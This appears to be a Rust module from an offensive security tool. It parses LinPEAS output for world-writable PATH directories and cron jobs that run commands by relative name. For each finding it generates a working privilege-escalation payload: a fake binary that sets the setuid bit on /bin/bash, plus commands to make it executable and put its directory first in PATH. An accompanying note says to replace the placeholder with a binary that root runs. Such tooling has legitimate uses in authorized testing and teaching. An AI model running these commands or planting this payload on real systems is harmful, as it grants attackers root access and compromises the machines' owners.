//! Detect PATH hijacking opportunities from LinPEAS output.

use regex::Regex;
use std::sync::OnceLock;

use crate::model::Finding;
use crate::util::first_token;

const WORLD_WRITABLE: [&str; 3] = ["/tmp", "/var/tmp", "/dev/shm"];

fn path_line_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"(?i)(?:current\s+)?PATH\s*[:=]\s*(\S+)").unwrap())
}

fn writable_marker_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"(?i)(/[\w/.\-]+)\s*\(writable\)").unwrap())
}

fn writable_dir_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(r"(?i)writable\s+dir(?:ectory)?\s+in\s+PATH\s*:\s*(/\S+)").unwrap()
    })
}

fn cron_line_re() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(r"^(?:[*\d/,\-]+\s+){4}[*\d/,\-]+\s+\S+\s+(\S.*)").unwrap()
    })
}

pub fn parse_path_section(section_text: &str) -> Vec<String> {
    let mut writable: Vec<String> = Vec::new();

    fn add(path: &str, seen: &mut Vec<String>, writable: &mut Vec<String>) {
        let path = path.trim_end_matches('/');
        if !path.is_empty() && !seen.iter().any(|s| s == path) {
            seen.push(path.to_string());
            writable.push(path.to_string());
        }
    }

    let mut seen: Vec<String> = Vec::new();
    for raw_line in section_text.lines() {
        let line = raw_line.trim();
        if line.is_empty() || line.starts_with('#') {
            continue;
        }

        // "Writable dir in PATH: /tmp"
        if let Some(m) = writable_dir_re().captures(line) {
            add(&m[1], &mut seen, &mut writable);
            continue;
        }

        // "/some/dir (writable)"
        for m in writable_marker_re().captures_iter(line) {
            add(&m[1], &mut seen, &mut writable);
        }

        // "Current PATH: /usr/local/bin:/tmp:/home/user/.local/bin"
        if let Some(m) = path_line_re().captures(line) {
            for component in m[1].split(':') {
                let component = component.trim_end_matches('/');
                if component.is_empty() {
                    continue;
                }
                if WORLD_WRITABLE
                    .iter()
                    .any(|d| component == *d || component.starts_with(&format!("{d}/")))
                {
                    add(component, &mut seen, &mut writable);
                }
            }
        }
    }

    writable
}

/// Return relative command names found in cron jobs or scripts in LinPEAS output.
pub fn find_relative_commands(section_text: &str) -> Vec<String> {
    let mut relatives: Vec<String> = Vec::new();
    let mut seen: Vec<String> = Vec::new();

    for raw_line in section_text.lines() {
        let line = raw_line.trim();
        if line.is_empty() || line.starts_with('#') {
            continue;
        }
        let Some(m) = cron_line_re().captures(line) else {
            continue;
        };
        let command_field = m[1].trim();
        let binary = first_token(command_field);
        if binary.starts_with('/') {
            continue;
        }
        if !seen.iter().any(|s| s == binary) {
            seen.push(binary.to_string());
            relatives.push(binary.to_string());
        }
    }
    relatives
}

pub fn generate_hijack_commands(writable_dir: &str) -> Vec<String> {
    generate_hijack_commands_with(writable_dir, "TARGET_BINARY")
}

pub fn generate_hijack_commands_with(writable_dir: &str, binary_name: &str) -> Vec<String> {
    let target = format!("{writable_dir}/{binary_name}");
    vec![
        format!("echo '#!/bin/bash' > {target}"),
        format!("echo 'chmod +s /bin/bash' >> {target}"),
        format!("chmod +x {target}"),
        format!("export PATH={writable_dir}:$PATH"),
    ]
}

pub fn analyze(section_text: &str) -> Vec<Finding> {
    parse_path_section(section_text)
        .into_iter()
        .map(|directory| Finding {
            writable_dir: Some(directory.clone()),
            severity: "HIGH".to_string(),
            ftype: "path_hijack".to_string(),
            commands: generate_hijack_commands(&directory),
            note: Some(
                "Replace TARGET_BINARY with the binary name called by root process".to_string(),
            ),
            ..Default::default()
        })
        .collect()
}
